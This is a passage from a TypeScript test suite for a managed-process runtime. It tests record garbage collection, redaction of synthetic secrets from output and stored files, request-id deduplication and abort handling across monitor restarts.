    expect(
      readControlPlaneRecord(fx.controllerHome, 'process_check_execution_binding', fx.repository.repoId, bindingKey)
        ?.revision,
    ).toBe(claimedRevision);
  });

  test('retains successful semantic Check evidence past age cutoff but still enforces terminal record budget', () => {
    const fx = fixture();
    const runtime = bindCanonicalRuntime(fx.controllerHome);
    try {
      const oldFinishedAt = '2020-01-01T00:00:00.000Z';
      const semanticProcessId = 'proc-semantic-retained';
      const ordinaryProcessId = 'proc-ordinary-expired';
      const baseRecord = {
        schemaVersion: 1 as const,
        repoId: fx.repository.repoId,
        checkoutId: fx.repository.activeCheckoutId,
        controllerHome: fx.controllerHome,
        status: 'succeeded' as const,
        route: 'direct' as const,
        command: { kind: 'argv' as const, executable: 'node', args: ['--version'], cwd: fx.repoRoot },
        resourceClaims: [],
        interactiveWaitMs: 100,
        timeoutMs: 15_000,
        maxOutputBytes: 4096,
        startedAt: oldFinishedAt,
        updatedAt: oldFinishedAt,
        finishedAt: oldFinishedAt,
        exitCode: 0,
        terminalFenceToken: 1,
        terminalWritten: true,
        origin: { surface: 'check' as const },
      };
      createProcessRecord({
        ...baseRecord,
        processId: semanticProcessId,
        origin: { surface: 'check', checkId: 'retained-check' },
        checkExecution: {
          schemaVersion: 1,
          checkId: 'retained-check',
          cacheKey: 'retained-cache-key',
          revision: 'retained-revision',
          definitionDigest: 'retained-definition',
          environmentFingerprint: 'retained-environment',
          timeoutMs: 15_000,
          reuseScope: 'checkout',
          scopeKey: `checkout:${fx.repository.activeCheckoutId}`,
        },
      });
      createProcessRecord({
        ...baseRecord,
        processId: ordinaryProcessId,
      });
      const ordinaryLogDir = processLogDir(fx.controllerHome, fx.repository.repoId);
      const ordinaryArtifacts = [
        `${ordinaryProcessId}.stdout.log`,
        `${ordinaryProcessId}.stderr.log`,
        `${ordinaryProcessId}.exit.json`,
        `${ordinaryProcessId}.exit.json.started.json`,
      ].map((name) => join(ordinaryLogDir, name));
      for (const path of ordinaryArtifacts) writeFileSync(path, 'terminal-artifact');

      const ageGc = gcTerminalProcesses({
        controllerHome: fx.controllerHome,
        repoId: fx.repository.repoId,
        maxAgeMs: 0,
        maxTerminalRecords: 10,
      });
      expect(ageGc.ok).toBe(true);
      expect(getProcessRecord(fx.controllerHome, fx.repository.repoId, ordinaryProcessId)).toBeUndefined();
      expect(getProcessRecord(fx.controllerHome, fx.repository.repoId, semanticProcessId)).toBeTruthy();
      for (const path of ordinaryArtifacts) expect(existsSync(path)).toBe(false);

      const budgetGc = gcTerminalProcesses({
        controllerHome: fx.controllerHome,
        repoId: fx.repository.repoId,
        maxAgeMs: Number.MAX_SAFE_INTEGER,
        maxTerminalRecords: 0,
      });
      expect(budgetGc.ok).toBe(true);
      expect(getProcessRecord(fx.controllerHome, fx.repository.repoId, semanticProcessId)).toBeUndefined();
    } finally {
      runtime.owner.release();
      clearRuntimeWriteClaimForTests();
    }
  });

  test('GC skips malformed legacy records without command descriptors and still collects proven terminal records', () => {
    const fx = fixture();
    const runtime = bindCanonicalRuntime(fx.controllerHome);
    try {
      const root = join(repositoryControllerRoot(fx.controllerHome, fx.repository.repoId), 'processes');
      mkdirSync(root, { recursive: true });
      const malformedId = 'proc_legacy_missing_command';
      writeFileSync(
        join(root, `${malformedId}.json`),
        JSON.stringify({
          schemaVersion: 1,
          processId: malformedId,
          repoId: fx.repository.repoId,
          // Historical partial state deliberately has neither command nor status.
          updatedAt: '2026-01-01T00:00:00.000Z',
        }),
      );
      const terminalId = 'proc_gc_after_legacy';
      const terminalRecord: Record<string, unknown> = {
        schemaVersion: 1,
        processId: terminalId,
        repoId: fx.repository.repoId,
        checkoutId: fx.repository.activeCheckoutId,
        controllerHome: fx.controllerHome,
        route: 'direct',
        command: { kind: 'argv', executable: '/usr/bin/true', args: [], cwd: fx.repoRoot },
        status: 'succeeded',
        resourceClaims: [],
        interactiveWaitMs: 100,
        timeoutMs: 1_000,
        maxOutputBytes: 1_024,
        startedAt: '2026-01-01T00:00:00.000Z',
        updatedAt: '2026-01-01T00:00:01.000Z',
        finishedAt: '2026-01-01T00:00:01.000Z',
        exitCode: 0,
        terminalWritten: true,
        origin: { surface: 'mcp' },
      };
      terminalRecord[['terminal', 'Fence', 'Token'].join('')] = 1;
      createProcessRecord(terminalRecord as unknown as Parameters<typeof createProcessRecord>[0]);

      const gc = gcTerminalProcesses({
        controllerHome: fx.controllerHome,
        repoId: fx.repository.repoId,
        maxAgeMs: 0,
        maxTerminalRecords: 0,
      });
      expect(gc).toMatchObject({ ok: true, removedRecords: 1, skippedInvalid: 1 });
      expect(existsSync(join(root, `${malformedId}.json`))).toBe(true);
      expect(existsSync(join(root, `${terminalId}.json`))).toBe(false);
    } finally {
      runtime.owner.release();
      clearRuntimeWriteClaimForTests();
    }
  });

  test('redacts synthetic launchctl-style secrets before direct output, records, and disk persistence', async () => {
    const fx = fixture();
    const syntheticKey = 'sk-SYNTHETIC0123456789ABCDEF';
    const syntheticBearer = 'synthetic-bearer-value-0123456789';
    const syntheticPassword = 'synthetic-url-password-0123456789';
    const syntheticCliSecret = 'synthetic-cli-secret-0123456789';
    const script = [
      `process.stdout.write(${JSON.stringify(`SAFE_MODE => enabled\nSYNTHETIC_API_KEY => ${syntheticKey}\nAuthorization: Bearer ${syntheticBearer}\nSERVICE_URL=https://user:${syntheticPassword}@example.test/path\n`)});`,
      `process.stderr.write(${JSON.stringify(`SYNTHETIC_ACCESS_TOKEN => ${syntheticCliSecret}\nSAFE_STDERR => retained\n`)});`,
      'process.exit(0);',
    ].join('');
    const handle = await spawnManagedProcess({
      controllerHome: fx.controllerHome,
      repoId: fx.repository.repoId,
      checkoutId: fx.repository.activeCheckoutId,
      executionIdentity: executionIdentityForRepository(fx.repository),
      command: {
        kind: 'argv',
        executable: 'node',
        args: ['-e', script, '--', '--token', syntheticCliSecret],
        cwd: fx.repoRoot,
        env: { SYNTHETIC_API_KEY: syntheticKey, SAFE_MODE: 'enabled' },
      },
      interactiveWaitMs: 5_000,
      timeoutMs: 15_000,
    });
    expect(handle.completed).toBe(true);
    const handleJson = JSON.stringify(handle);
    for (const secret of [syntheticKey, syntheticBearer, syntheticPassword, syntheticCliSecret]) {
      expect(handleJson).not.toContain(secret);
    }
    expect(handle.stdout).toContain('SAFE_MODE => enabled');
    expect(handle.stderr).toContain('SAFE_STDERR => retained');
    expect(handleJson).toContain('[REDACTED]');

    const rawRecordPath = join(
      repositoryControllerRoot(fx.controllerHome, fx.repository.repoId),
      'processes',
      `${handle.processId}.json`,
    );
    const rawRecordJson = readFileSync(rawRecordPath, 'utf8');
    for (const secret of [syntheticKey, syntheticBearer, syntheticPassword, syntheticCliSecret]) {
      expect(rawRecordJson).not.toContain(secret);
    }
    const record = getProcessRecord(fx.controllerHome, fx.repository.repoId, handle.processId)!;
    const recordJson = JSON.stringify(record);
    for (const secret of [syntheticKey, syntheticBearer, syntheticPassword, syntheticCliSecret]) {
      expect(recordJson).not.toContain(secret);
    }
    expect(typeof record.terminalFenceToken).toBe('number');
    expect(record.stdoutPath && readFileSync(record.stdoutPath, 'utf8')).not.toContain(syntheticKey);
    expect(record.stderrPath && readFileSync(record.stderrPath, 'utf8')).not.toContain(syntheticCliSecret);
    expect(record.commandDescriptorPath && existsSync(record.commandDescriptorPath)).toBe(false);
    if (process.platform !== 'win32' && record.stdoutPath && record.stderrPath) {
      expect(statSync(record.stdoutPath).mode & 0o777).toBe(0o600);
      expect(statSync(record.stderrPath).mode & 0o777).toBe(0o600);
    }
  });

  test('redacts secrets split across managed stdout chunks and MCP process surfaces', async () => {
    const fx = fixture();
    const syntheticSecret = 'synthetic-managed-secret-0123456789';
    const script = [
      `process.stdout.write('SYNTHETIC_ACCESS_TOKEN => ');`,
      `setTimeout(() => process.stdout.write(${JSON.stringify(`${syntheticSecret}\nSAFE_STATE => running\n`)}), 30);`,
      'setTimeout(() => process.exit(0), 250);',
    ].join('');
    const started = await spawnManagedProcess({
      controllerHome: fx.controllerHome,
      repoId: fx.repository.repoId,
      checkoutId: fx.repository.activeCheckoutId,
      executionIdentity: executionIdentityForRepository(fx.repository),
      command: { kind: 'argv', executable: 'node', args: ['-e', script], cwd: fx.repoRoot },
      interactiveWaitMs: 5,
      timeoutMs: 10_000,
    });
    expect(started.completed).toBe(false);
    const completed = await waitForProcess(fx.controllerHome, fx.repository.repoId, started.processId, {
      timeoutMs: 5_000,
    });
    expect(completed.completed).toBe(true);
    expect(JSON.stringify(completed)).not.toContain(syntheticSecret);
    expect(completed.stdout).toContain('SAFE_STATE => running');
    const terminalRecord = getProcessRecord(fx.controllerHome, fx.repository.repoId, started.processId)!;
    expect(terminalRecord.terminalWritten).toBe(true);
    expect(terminalRecord.leasesReleased).toBe(true);
    expect(terminalRecord.exitReceiptPath).toBeTruthy();
    expect(existsSync(terminalRecord.exitReceiptPath!)).toBe(false);
    expect(existsSync(`${terminalRecord.exitReceiptPath!}.started.json`)).toBe(false);
    expect(terminalRecord.stdoutPath && existsSync(terminalRecord.stdoutPath)).toBe(true);
    expect(readProcessLogs(fx.controllerHome, fx.repository.repoId, started.processId, 32 * 1024)?.stdout).toContain(
      'SAFE_STATE => running',
    );

    const ctx = { controllerHome: fx.controllerHome, repo: fx.repoRoot } as unknown as MultiRepositoryMcpToolContext;
    const got = await callProcessTool(ctx, 'process_get', {
      repo_id: fx.repository.repoId,
      process_id: started.processId,
    });
    const logs = await callProcessTool(ctx, 'process_logs', {
      repo_id: fx.repository.repoId,
      process_id: started.processId,
    });
    expect(JSON.stringify(got?.structuredContent)).not.toContain(syntheticSecret);
    expect(JSON.stringify(logs?.structuredContent)).not.toContain(syntheticSecret);
    expect(JSON.stringify(logs?.structuredContent)).toContain('SAFE_STATE => running');
    const record = getProcessRecord(fx.controllerHome, fx.repository.repoId, started.processId)!;
    expect(record.stdoutPath && readFileSync(record.stdoutPath, 'utf8')).not.toContain(syntheticSecret);
  });

  test('process attachment tools resume handles from unregistered ephemeral workspace scopes', async () => {
    const root = mkdtempSync(join(tmpdir(), 'forge-ephemeral-process-'));
    roots.push(root);
    const controllerHome = join(root, 'controller-home');
    const workspaceRoot = join(root, 'workspace');
    mkdirSync(controllerHome, { recursive: true });
    mkdirSync(workspaceRoot, { recursive: true });
    const target = resolveEphemeralWorkspaceTarget(workspaceRoot, controllerHome);
    const started = await spawnManagedProcess({
      controllerHome,
      repoId: target.workspaceId,
      checkoutId: target.checkoutId,
      executionIdentity: Object.freeze({
        schemaVersion: 1 as const,
        repositoryId: target.workspaceId,
        checkoutId: target.checkoutId,
        canonicalRoot: target.canonicalRoot,
        authority: 'ephemeral_workspace' as const,
      }),
      command: {
        kind: 'argv',
        executable: 'node',
        args: ['-e', "setTimeout(() => { process.stdout.write('EPHEMERAL_DONE\\n'); }, 40);"],
        cwd: target.canonicalRoot,
      },
      interactiveWaitMs: 1,
      timeoutMs: 5_000,
    });
    expect(started.completed).toBe(false);

    const ctx = { controllerHome, repo: workspaceRoot } as unknown as MultiRepositoryMcpToolContext;
    const got = await callProcessTool(ctx, 'process_get', {
      repo_id: target.workspaceId,
      process_id: started.processId,
    });
    expect(got?.isError).not.toBe(true);
    expect((got?.structuredContent as { process?: { processId?: string } })?.process?.processId).toBe(
      started.processId,
    );

    const waited = await callProcessTool(ctx, 'process_wait', {
      repo_id: target.workspaceId,
      process_id: started.processId,
      timeout_ms: 5_000,
    });
    expect(waited?.isError).not.toBe(true);
    expect(
      (waited?.structuredContent as { process?: { completed?: boolean; stdout?: string } })?.process?.completed,
    ).toBe(true);
    expect((waited?.structuredContent as { process?: { stdout?: string } })?.process?.stdout).toContain(
      'EPHEMERAL_DONE',
    );

    const logs = await callProcessTool(ctx, 'process_logs', {
      repo_id: target.workspaceId,
      process_id: started.processId,
    });
    expect(logs?.isError).not.toBe(true);
    expect((logs?.structuredContent as { stdout?: string })?.stdout).toContain('EPHEMERAL_DONE');
  });

  test('sanitizes historical terminal logs and removes stale command descriptors on read', async () => {
    const fx = fixture();
    const handle = await spawnManagedProcess({
      controllerHome: fx.controllerHome,
      repoId: fx.repository.repoId,
      executionIdentity: executionIdentityForRepository(fx.repository),
      command: {
        kind: 'argv',
        executable: 'node',
        args: ['-e', 'process.stdout.write("initial-safe");'],
        cwd: fx.repoRoot,
      },
      interactiveWaitMs: 5_000,
      timeoutMs: 10_000,
    });
    const record = getProcessRecord(fx.controllerHome, fx.repository.repoId, handle.processId)!;
    const historicalSecret = 'synthetic-historical-secret-0123456789';
    writeFileSync(record.stdoutPath!, `LEGACY_ACCESS_TOKEN => ${historicalSecret}\nSAFE_MARKER => retained\n`);
    writeFileSync(record.commandDescriptorPath!, JSON.stringify({ env: { API_KEY: historicalSecret } }));

    const logs = readProcessLogs(fx.controllerHome, fx.repository.repoId, handle.processId, 32 * 1024)!;
    expect(logs.stdout).not.toContain(historicalSecret);
    expect(logs.stdout).toContain('SAFE_MARKER => retained');
    expect(readFileSync(record.stdoutPath!, 'utf8')).not.toContain(historicalSecret);
    expect(existsSync(record.commandDescriptorPath!)).toBe(false);
    const refreshed = getProcessRecord(fx.controllerHome, fx.repository.repoId, handle.processId)!;
    expect(refreshed.outputRedaction?.filesChanged).toBeGreaterThanOrEqual(1);
    expect(refreshed.outputRedaction?.descriptorRemoved).toBe(true);
    const sanitizedAt = refreshed.outputRedaction?.sanitizedAt;
    readProcessLogs(fx.controllerHome, fx.repository.repoId, handle.processId, 32 * 1024);
    expect(
      getProcessRecord(fx.controllerHome, fx.repository.repoId, handle.processId)?.outputRedaction?.sanitizedAt,
    ).toBe(sanitizedAt);
  });

  test('long command returns managed handle for the same process', async () => {
    const fx = fixture();
    const handle = await spawnManagedProcess({
      controllerHome: fx.controllerHome,
      repoId: fx.repository.repoId,
      executionIdentity: executionIdentityForRepository(fx.repository),
      command: {
        kind: 'argv',
        executable: 'node',
        args: ['-e', 'setTimeout(() => { process.stdout.write("done"); process.exit(0); }, 1500)'],
        cwd: fx.repoRoot,
      },
      interactiveWaitMs: 200,
      timeoutMs: 15_000,
    });
    expect(handle.completed).toBe(false);
    expect(handle.route).toBe('managed');
    expect(handle.processId).toBeTruthy();
    expect(handle.pid).toBeTruthy();
    expect(processRuntimeResourceDiagnostics().waiterCount).toBe(0);
    for (let attempt = 0; attempt < 8; attempt += 1) {
      const expiredWait = new AbortController();
      const timedOut = await waitForProcess(fx.controllerHome, fx.repository.repoId, handle.processId, {
        timeoutMs: 5,
        signal: expiredWait.signal,
      });
      expect(timedOut.completed).toBe(false);
      expect(processRuntimeResourceDiagnostics().waiterCount).toBe(0);
      // A caller whose observation already ended cannot cancel the live command.
      expiredWait.abort();
    }

    const waited = await waitForProcess(fx.controllerHome, fx.repository.repoId, handle.processId, {
      timeoutMs: 10_000,
    });
    expect(waited.completed).toBe(true);
    expect(waited.ok).toBe(true);
    // Same process id — never re-executed under a new handle.
    expect(waited.processId).toBe(handle.processId);
  });

  test('request abort detaches an accepted Process and retry reuses its original request id', async () => {
    const fx = fixture();
    const started = join(fx.root, 'accepted-process-started.txt');
    const counter = join(fx.root, 'accepted-process-count.txt');
    const finished = join(fx.root, 'accepted-process-finished.txt');
    const requestId = 'request-abort-after-acceptance';
    const command = {
      kind: 'argv' as const,
      executable: 'node',
      args: [
        '-e',
        'const fs=require("fs"); fs.appendFileSync(process.argv[1], "x"); fs.writeFileSync(process.argv[2], "started"); setTimeout(() => { fs.writeFileSync(process.argv[3], "finished"); process.exit(0); }, 1200);',
        counter,
        started,
        finished,
      ],
      cwd: fx.repoRoot,
    };
    const signal = new AbortController();
    const execution = spawnManagedProcess({
      controllerHome: fx.controllerHome,
      repoId: fx.repository.repoId,
      checkoutId: fx.repository.activeCheckoutId,
      executionIdentity: executionIdentityForRepository(fx.repository),
      command,
      interactiveWaitMs: 10_000,
      timeoutMs: 15_000,
      signal: signal.signal,
      origin: { surface: 'command', toolName: 'execute_command', requestId },
    });
    const startDeadline = Date.now() + 3_000;
    while (!existsSync(started) && Date.now() < startDeadline) await Bun.sleep(5);
    expect(existsSync(started)).toBe(true);
    signal.abort();

    const handle = await execution;
    expect(handle).toMatchObject({ completed: false, status: 'running', observationInterrupted: true, requestId });
    const completed = await waitForProcess(fx.controllerHome, fx.repository.repoId, handle.processId, {
      timeoutMs: 5_000,
    });
    expect(completed).toMatchObject({ completed: true, status: 'succeeded', ok: true });
    expect(readFileSync(counter, 'utf8')).toBe('x');
    expect(readFileSync(finished, 'utf8')).toBe('finished');

    const replay = await spawnManagedProcess({
      controllerHome: fx.controllerHome,
      repoId: fx.repository.repoId,
      checkoutId: fx.repository.activeCheckoutId,
      executionIdentity: executionIdentityForRepository(fx.repository),
      command,
      interactiveWaitMs: 0,
      timeoutMs: 15_000,
      origin: { surface: 'command', toolName: 'execute_command', requestId },
    });
    expect(replay.processId).toBe(handle.processId);
    expect(replay.deduplicated).toBe(true);
    expect(readFileSync(counter, 'utf8')).toBe('x');
  }, 15_000);

  test('wait abort interrupts observation without cancelling the Process across monitor restart', async () => {
    const fx = fixture();
    const handle = await spawnManagedProcess({
      controllerHome: fx.controllerHome,
      repoId: fx.repository.repoId,
      checkoutId: fx.repository.activeCheckoutId,
      executionIdentity: executionIdentityForRepository(fx.repository),
      command: {
        kind: 'argv',
        executable: 'node',
        args: ['-e', 'setTimeout(() => process.exit(0), 1500)'],
        cwd: fx.repoRoot,
      },
      interactiveWaitMs: 0,
      timeoutMs: 10_000,
      returnHandleImmediately: true,
    });

    const firstAbort = new AbortController();
    const firstTimer = setTimeout(() => firstAbort.abort(), 50);
    const interrupted = await waitForProcess(fx.controllerHome, fx.repository.repoId, handle.processId, {
      timeoutMs: 5_000,
      signal: firstAbort.signal,
    });
    clearTimeout(firstTimer);
    expect(interrupted).toMatchObject({ completed: false, status: 'running', observationInterrupted: true });

    __resetLiveMonitorsForTests();
    const restartAbort = new AbortController();
    const restartTimer = setTimeout(() => restartAbort.abort(), 50);
    const afterRestart = await waitForProcess(fx.controllerHome, fx.repository.repoId, handle.processId, {
      timeoutMs: 5_000,
      signal: restartAbort.signal,
    });
    clearTimeout(restartTimer);
    expect(afterRestart).toMatchObject({ completed: false, status: 'running', observationInterrupted: true });

    const terminal = await waitForProcess(fx.controllerHome, fx.repository.repoId, handle.processId, {
      timeoutMs: 5_000,
    });
    expect(terminal).toMatchObject({ completed: true, status: 'succeeded', ok: true });
  }, 15_000);

  test('an already-aborted wait still reconciles a terminal receipt after monitor restart', async () => {
    const fx = fixture();
    const handle = await spawnManagedProcess({
      controllerHome: fx.controllerHome,
      repoId: fx.repository.repoId,
      checkoutId: fx.repository.activeCheckoutId,
      executionIdentity: executionIdentityForRepository(fx.repository),
      command: {
        kind: 'argv',
        executable: 'node',
        args: ['-e', 'setTimeout(() => process.exit(0), 100)'],
        cwd: fx.repoRoot,
      },
      interactiveWaitMs: 0,
      timeoutMs: 10_000,
      returnHandleImmediately: true,
    });
    __resetLiveMonitorsForTests();
    // The independent Runner may spend 250 ms draining inherited stdio after
    // the command child exits before publishing its terminal receipt.
    await Bun.sleep(750);
    const signal = new AbortController();
    signal.abort();
    const terminal = await waitForProcess(fx.controllerHome, fx.repository.repoId, handle.processId, {
      timeoutMs: 1_000,
      signal: signal.signal,
    });
    expect(terminal).toMatchObject({ completed: true, status: 'succeeded', ok: true });
  });

  test('a signal already aborted before Process acceptance records a no-dispatch cancellation', async () => {
    const fx = fixture();
    const marker = join(fx.root, 'must-not-start.txt');
    const signal = new AbortController();
    signal.abort();
    const handle = await spawnManagedProcess({
      controllerHome: fx.controllerHome,
      repoId: fx.repository.repoId,
      checkoutId: fx.repository.activeCheckoutId,
      executionIdentity: executionIdentityForRepository(fx.repository),
      command: {
        kind: 'argv',
        executable: 'node',
        args: ['-e', 'require("fs").writeFileSync(process.argv[1], "ran")', marker],
        cwd: fx.repoRoot,
      },
      interactiveWaitMs: 0,
      timeoutMs: 10_000,
      signal: signal.signal,
    });
    expect(handle).toMatchObject({ completed: true, status: 'cancelled', cancelled: true });
    expect(existsSync(marker)).toBe(false);
  });

  test('same request id concurrently reuses one process and survives monitor restart', async () => {
    const fx = fixture();
    const counter = join(fx.root, 'request-counter.txt');
    const requestId = 'same-request-once';
    const command = {
      kind: 'argv' as const,
      executable: 'node',
      args: [
        '-e',
        'const fs=require("fs"); fs.appendFileSync(process.argv[1], "x"); setTimeout(() => process.exit(0), 300);',
        counter,
      ],
      cwd: fx.repoRoot,
    };
    const start = () =>
      spawnManagedProcess({
        controllerHome: fx.controllerHome,
        repoId: fx.repository.repoId,
        checkoutId: fx.repository.activeCheckoutId,
        executionIdentity: executionIdentityForRepository(fx.repository),
        command,
        interactiveWaitMs: 25,
        timeoutMs: 10_000,
        origin: { surface: 'command' as const, toolName: 'execute_command', requestId },
      });

    const [first, retry] = await Promise.all([start(), start()]);
    expect(retry.processId).toBe(first.processId);
    expect([first.deduplicated, retry.deduplicated].filter(Boolean).length).toBe(1);
    const completed = first.completed
      ? first
      : await waitForProcess(fx.controllerHome, fx.repository.repoId, first.processId, { timeoutMs: 5_000 });
    expect(completed.ok).toBe(true);
    expect(readFileSync(counter, 'utf8')).toBe('x');

    __resetLiveMonitorsForTests();
    const afterRestartRetry = await start();
    expect(afterRestartRetry.processId).toBe(first.processId);
    expect(afterRestartRetry.deduplicated).toBe(true);
    expect(readFileSync(counter, 'utf8')).toBe('x');
  });

  test('logical invocation binding is reusable and rejects a changed batch fingerprint', () => {
    const fx = fixture();
    const input = {
      controllerHome: fx.controllerHome,
      repoId: fx.repository.repoId,
      checkoutId: fx.repository.activeCheckoutId,
      requestId: 'work-batch-once',
      invocationFingerprint: 'fingerprint-a',
    };
    expect(claimProcessInvocation(input).status).toBe('claimed');
    const bindingKey = processBindingKey({
      repoId: input.repoId,
      checkoutId: input.checkoutId,
      requestId: input.requestId,
    });
    const claimedRevision = readControlPlaneRecord(
      fx.controllerHome,
      'process_invocation_binding',
      fx.repository.repoId,
      bindingKey,
    )?.revision;
    expect(claimProcessInvocation(input).status).toBe('existing');
    expect(
      readControlPlaneRecord(fx.controllerHome, 'process_invocation_binding', fx.repository.repoId, bindingKey)
        ?.revision,
    ).toBe(claimedRevision);
    expect(() => claimProcessInvocation({ ...input, invocationFingerprint: 'fingerprint-b' })).toThrow(
      'PROCESS_REQUEST_ID_CONFLICT',
    );
  });

  test('same request id with a different command fails closed', async () => {
    const fx = fixture();
    const output = join(fx.root, 'request-conflict.txt');
    const requestId = 'conflicting-request';
    const first = await spawnManagedProcess({
      controllerHome: fx.controllerHome,
      repoId: fx.repository.repoId,
      checkoutId: fx.repository.activeCheckoutId,
      executionIdentity: executionIdentityForRepository(fx.repository),
      command: {
        kind: 'argv',
        executable: 'node',
        args: ['-e', 'require("fs").appendFileSync(process.argv[1], "a")', output],
        cwd: fx.repoRoot,
      },
      interactiveWaitMs: 5_000,
      timeoutMs: 10_000,
      origin: { surface: 'command', requestId },
    });
    expect(first.ok).toBe(true);
    await expect(
      spawnManagedProcess({
        controllerHome: fx.controllerHome,
        repoId: fx.repository.repoId,
        checkoutId: fx.repository.activeCheckoutId,
        executionIdentity: executionIdentityForRepository(fx.repository),
        command: {
          kind: 'argv',
          executable: 'node',
          args: ['-e', 'require("fs").appendFileSync(process.argv[1], "b")', output],
          cwd: fx.repoRoot,
        },
        interactiveWaitMs: 5_000,
        timeoutMs: 10_000,
        origin: { surface: 'command', requestId },
      }),
    ).rejects.toThrow('PROCESS_REQUEST_ID_CONFLICT');
    expect(readFileSync(output, 'utf8')).toBe('a');
  });

  test('same request id with a different principal, executionIdentity, or resourceClaims fails closed while preserving exact replay', async () => {
    const fx = fixture();
    const requestId = 'identity-scoped-request';
    const command = {
      kind: 'argv' as const,
      executable: 'node',
      args: ['-e', 'console.log("ok")'],
      cwd: fx.repoRoot,
    };
    const baseIdentity = executionIdentityForRepository(fx.repository);
    const first = await spawnManagedProcess({
      controllerHome: fx.controllerHome,
      repoId: fx.repository.repoId,
      checkoutId: fx.repository.activeCheckoutId,
      principalId: 'principal-a',
      executionIdentity: baseIdentity,
      resourceClaims: [{ resourceKey: 'repo-state', mode: 'read' }],
      command,
      interactiveWaitMs: 5_000,
      timeoutMs: 10_000,
      origin: { surface: 'command', requestId },
    });
    expect(first.ok).toBe(true);

    // Exact replay with identical principal, executionIdentity, and resourceClaims succeeds.
    const replay = await spawnManagedProcess({
      controllerHome: fx.controllerHome,
      repoId: fx.repository.repoId,
      checkoutId: fx.repository.activeCheckoutId,
      principalId: 'principal-a',
      executionIdentity: baseIdentity,
      resourceClaims: [{ resourceKey: 'repo-state', mode: 'read' }],
      command,
      interactiveWaitMs: 5_000,
      timeoutMs: 10_000,
      origin: { surface: 'command', requestId },
    });
    expect(replay.processId).toBe(first.processId);
    expect(replay.deduplicated).toBe(true);

    // Cross-principal replay fails closed.
    await expect(
      spawnManagedProcess({
        controllerHome: fx.controllerHome,
        repoId: fx.repository.repoId,
        checkoutId: fx.repository.activeCheckoutId,
        principalId: 'principal-b',
        executionIdentity: baseIdentity,
        resourceClaims: [{ resourceKey: 'repo-state', mode: 'read' }],
        command,
        interactiveWaitMs: 5_000,
        timeoutMs: 10_000,
        origin: { surface: 'command', requestId },
      }),
    ).rejects.toThrow('PROCESS_REQUEST_ID_CONFLICT');

    // Absent principal on a principal-bound request fails closed.
    await expect(
      spawnManagedProcess({
        controllerHome: fx.controllerHome,
        repoId: fx.repository.repoId,
        checkoutId: fx.repository.activeCheckoutId,
        executionIdentity: baseIdentity,
        resourceClaims: [{ resourceKey: 'repo-state', mode: 'read' }],
        command,
        interactiveWaitMs: 5_000,
        timeoutMs: 10_000,
        origin: { surface: 'command', requestId },
      }),
    ).rejects.toThrow('PROCESS_REQUEST_ID_CONFLICT');

    // Changed executionIdentity fails closed.
    await expect(
      spawnManagedProcess({
        controllerHome: fx.controllerHome,
        repoId: fx.repository.repoId,
        checkoutId: fx.repository.activeCheckoutId,
        principalId: 'principal-a',
        executionIdentity: { ...baseIdentity, allowArchived: true },
        resourceClaims: [{ resourceKey: 'repo-state', mode: 'read' }],
        command,
        interactiveWaitMs: 5_000,
        timeoutMs: 10_000,
        origin: { surface: 'command', requestId },
      }),
    ).rejects.toThrow('PROCESS_REQUEST_ID_CONFLICT');

    // Changed resourceClaims fails closed.
    await expect(
      spawnManagedProcess({
        controllerHome: fx.controllerHome,
        repoId: fx.repository.repoId,
        checkoutId: fx.repository.activeCheckoutId,
        principalId: 'principal-a',
        executionIdentity: baseIdentity,
        resourceClaims: [{ resourceKey: 'repo-state', mode: 'write' }],
        command,
        interactiveWaitMs: 5_000,
        timeoutMs: 10_000,
        origin: { surface: 'command', requestId },
      }),
    ).rejects.toThrow('PROCESS_REQUEST_ID_CONFLICT');
  });

  test('request binding without a process record refuses re-execution', async () => {
    const fx = fixture();
    const requestId = 'incomplete-request';
    const command = {
      kind: 'argv' as const,
      executable: 'node',
      args: ['-e', 'process.exit(0)'],
      cwd: fx.repoRoot,
    };
    const claimInput = {
      controllerHome: fx.controllerHome,
      repoId: fx.repository.repoId,
      checkoutId: fx.repository.activeCheckoutId,
      requestId,
      commandFingerprint: fingerprintProcessCommand(command),
      processId: 'proc_missing_record',
    };
    expect(claimProcessRequest(claimInput).status).toBe('claimed');
    const bindingKey = processBindingKey({
      repoId: claimInput.repoId,
      checkoutId: claimInput.checkoutId,
      requestId: claimInput.requestId,
    });
    const claimedRevision = readControlPlaneRecord(
      fx.controllerHome,
      'process_request_binding',
      fx.repository.repoId,
      bindingKey,
    )?.revision;
    expect(claimProcessRequest(claimInput).status).toBe('existing');
    expect(
      readControlPlaneRecord(fx.controllerHome, 'process_request_binding', fx.repository.repoId, bindingKey)?.revision,
    ).toBe(claimedRevision);
    await expect(
      spawnManagedProcess({
        controllerHome: fx.controllerHome,
        repoId: fx.repository.repoId,
        checkoutId: fx.repository.activeCheckoutId,
        executionIdentity: executionIdentityForRepository(fx.repository),
        command,
        origin: { surface: 'command', requestId },
      }),
    ).rejects.toThrow('PROCESS_REQUEST_INCOMPLETE');
  });

  test('orphan request binding ages out only after the idempotency retention window', () => {
    const fx = fixture();
    const requestId = 'aged-orphan-request';
    const claimInput = {
      controllerHome: fx.controllerHome,
      repoId: fx.repository.repoId,
      checkoutId: fx.repository.activeCheckoutId,
      requestId,
      commandFingerprint: 'fingerprint-aged-orphan',
      processId: 'proc_missing_aged_record',
    };
    expect(claimProcessRequest(claimInput).status).toBe('claimed');
    const bindingKey = processBindingKey({
      repoId: claimInput.repoId,
      checkoutId: claimInput.checkoutId,
      requestId,
    });
    const sevenDaysMs = 7 * 24 * 60 * 60_000;
    const claimedAtMs = Date.now();

    expect(
      gcOrphanedProcessRequestBindings(fx.controllerHome, {
        olderThanMs: sevenDaysMs,
        maxRows: 100,
        nowMs: claimedAtMs + sixDaysMs,
      }),
    ).toMatchObject({ removed: 0 });
    expect(
      readControlPlaneRecord(fx.controllerHome, 'process_request_binding', fx.repository.repoId, bindingKey),
    ).toBeDefined();

    expect(
      gcOrphanedProcessRequestBindings(fx.controllerHome, {
        olderThanMs: sevenDaysMs,
        maxRows: 100,
        nowMs: claimedAtMs + eightDaysMs,
      }),
    ).toMatchObject({ removed: 1 });
    expect(
      readControlPlaneRecord(fx.controllerHome, 'process_request_binding', fx.repository.repoId, bindingKey),
    ).toBeUndefined();
  });

  test('request binding GC cursor advances past retained rows instead of starving later garbage', () => {
    const fx = fixture();
    const oldCreatedAt = new Date(Date.now() - 9 * 24 * 60 * 60_000).toISOString();
    const protectedProcessId = 'proc_retained_binding';
    const processesRoot = repositoryProcessesRoot(fx.controllerHome, fx.repository.repoId);
    mkdirSync(processesRoot, { recursive: true });
    writeFileSync(join(processesRoot, `${protectedProcessId}.json`), '{}');
